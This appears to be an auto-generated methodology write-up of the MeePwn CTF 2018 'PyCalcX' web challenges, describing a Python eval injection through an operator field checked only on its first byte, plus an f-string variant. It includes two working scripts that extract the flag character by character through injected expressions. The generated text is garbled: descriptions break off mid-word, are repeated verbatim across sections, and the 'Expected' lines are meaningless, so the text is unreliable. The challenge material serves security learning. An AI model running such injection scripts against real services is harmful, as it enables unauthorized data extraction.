# PyCalcX (web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F658FF26E2D91F8C`
> Repository: p4-team/ctf
> Original path: 2018-07-13-meepwn-ctf/web_pycalcx/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/web_pycalcx/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018 07 13 Meepwn CTF
**Difficulty:** 

## Description

In the first challenge we get access to a webpage which can evaluate some python for us. The flag is loaded into the memory, so we basically have a Python Jailbreak to solve. We get the source code of the challenge. The important things are: 1. We can see only integer or boolean output. 2. Parameters are sanitized, and stringified. 3. Types of parameters have to match. 4. The final payload to eval is str(repr(value1)) + str(op) + str(repr(value2)) which means for example 'a' + '+' + 'b' The vulnerability is here: The operator can be 2-bytes long (like ==), but only the first byte is checked! This means for example that we can use operator +' and therefore close the ' quote. This means we cou

## Concept

In the first challenge we get access to a webpage which can evaluate some python for us. The flag is loaded into the memory, so we basically have a Python Jailbreak to solve. We get the source code of the challenge. The important things are: 1. We can see only integer or boolean output. 2. Parameters are sanitized, and stringified. 3. Types of parameters have to match. 4. The final payload to eval is str(repr(value1)) + str(op) + str(repr(value2)) which means for example 'a' + '+' + 'b' The vulnerability is here: The operator can be 2-bytes long (like ==), but only the first byte is checked! This means for example that we can use operator +' and therefore close the ' quote. This means we cou

## Objective

Reproduce the documented solution for PyCalcX (web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PyCalcX (64 solved, 100p)
- PyCalcX (64 solved, 100p) (command 2)
- PyCalcX (64 solved, 100p) (command 3)
- PyCalcX2 (54 solved, 100p)

## Tools

python, strings

## Phases

### exploitation: PyCalcX (64 solved, 100p)

In the first challenge we get access to a webpage which can evaluate some python for us. The flag is loaded into the memory, so we basically have a Python Jailbreak to solve. We get the source code of the challenge. The important things are: 1. We can see only integer or boolean output. 2. Parameters are sanitized, and stringified. 3. Types of parameters have to match. 4. The final payload to eval is str(repr(value1)) + str(op) + str(repr(value2)) which means for example 'a' + '+' + 'b' The vuln

```python
def get_op(val):
        val = str(val)[:2]
        list_ops = ['+','-','/','*','=','!']
        if val == '' or val[0] not in list_ops:
            print('Invalid op')
            sys.exit(0)
        return val
```

**Expected:** output.

### exploitation: PyCalcX (64 solved, 100p) (command 2)

In the first challenge we get access to a webpage which can evaluate some python for us. The flag is loaded into the memory, so we basically have a Python Jailbreak to solve. We get the source code of the challenge. The important things are: 1. We can see only integer or boolean output. 2. Parameters are sanitized, and stringified. 3. Types of parameters have to match. 4. The final payload to eval is str(repr(value1)) + str(op) + str(repr(value2)) which means for example 'a' + '+' + 'b' The vuln

```python
if 'source' in arguments:
    source = arguments['source'].value
```

**Expected:** output.

### exploitation: PyCalcX (64 solved, 100p) (command 3)

In the first challenge we get access to a webpage which can evaluate some python for us. The flag is loaded into the memory, so we basically have a Python Jailbreak to solve. We get the source code of the challenge. The important things are: 1. We can see only integer or boolean output. 2. Parameters are sanitized, and stringified. 3. Types of parameters have to match. 4. The final payload to eval is str(repr(value1)) + str(op) + str(repr(value2)) which means for example 'a' + '+' + 'b' The vuln

```python
import re
import string
import urllib

import requests

def main():
    flag = "M"
    while True:
        prev = 0
        for i in range(255):
            c = chr(i)
            if c in string.printable:
                source = urllib.quote_plus(flag + c)
                op = urllib.quote_plus("+'")
                arg2 = urllib.quote_plus("+FLAG and FLAG>source#")
                result = requests.get("http://{target_ip}/cgi-bin/server.py?source=%s&value1=x&op=%s&value2=%s" % (source, op, arg2)).text
                if ">>>>" in result:
                    res = re.findall(">>>>.*", result, re.DOTALL)[0]
                    if "False" in res:
                        flag += prev
                        print(flag)
                        break
                    else:
                        prev = c

main()
```

**Expected:** output.

### exploitation: PyCalcX2 (54 solved, 100p)

Second level of the challenge is very similar. We also get the source code The difference is very tiny: Which means the operator also passes via blacklist, and therefore cannot contain ' any more. But we can still inject something behind the operator! We guessed that our first solution was unintended, but the flag suggested that intended solution has something to do with new Python features. We looked at release notes and we found an interesting article: https://www.python.org/dev/peps/pep-0498/

```python
op = get_op(get_value(arguments['op'].value))
```

**Expected:** returns True and False or 14 returns 14.

### exploitation: PyCalcX2 (54 solved, 100p) (command 2)

Second level of the challenge is very similar. We also get the source code The difference is very tiny: Which means the operator also passes via blacklist, and therefore cannot contain ' any more. But we can still inject something behind the operator! We guessed that our first solution was unintended, but the flag suggested that intended solution has something to do with new Python features. We looked at release notes and we found an interesting article: https://www.python.org/dev/peps/pep-0498/

```python
import re
import string
import urllib

import requests

def main():
    flag = "M"
    while True:
        prev = 0
        for i in range(255):
            c = chr(i)
            if c in string.printable:
                print('testing', c)
                arg1 = urllib.quote_plus("T")
                op = urllib.quote_plus("+f")
                arg2 = urllib.quote_plus("<REDACTED_FLAG>")
                result = requests.get("http://{target_ip}/cgi-bin/server.py?source=%s&value1=%s&op=%s&value2=%s" % (flag + c, arg1, op, arg2)).text
                if ">>>>" in result:
                    res = re.findall(">>>>.*", result, re.DOTALL)[0]
                    if "True" in res:
                        flag += prev
                        print(flag)
                        break
                    else:
                        prev = c

main()
```

**Expected:** returns True and False or 14 returns 14.

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-13-meepwn-ctf/web_pycalcx/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/web_pycalcx/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
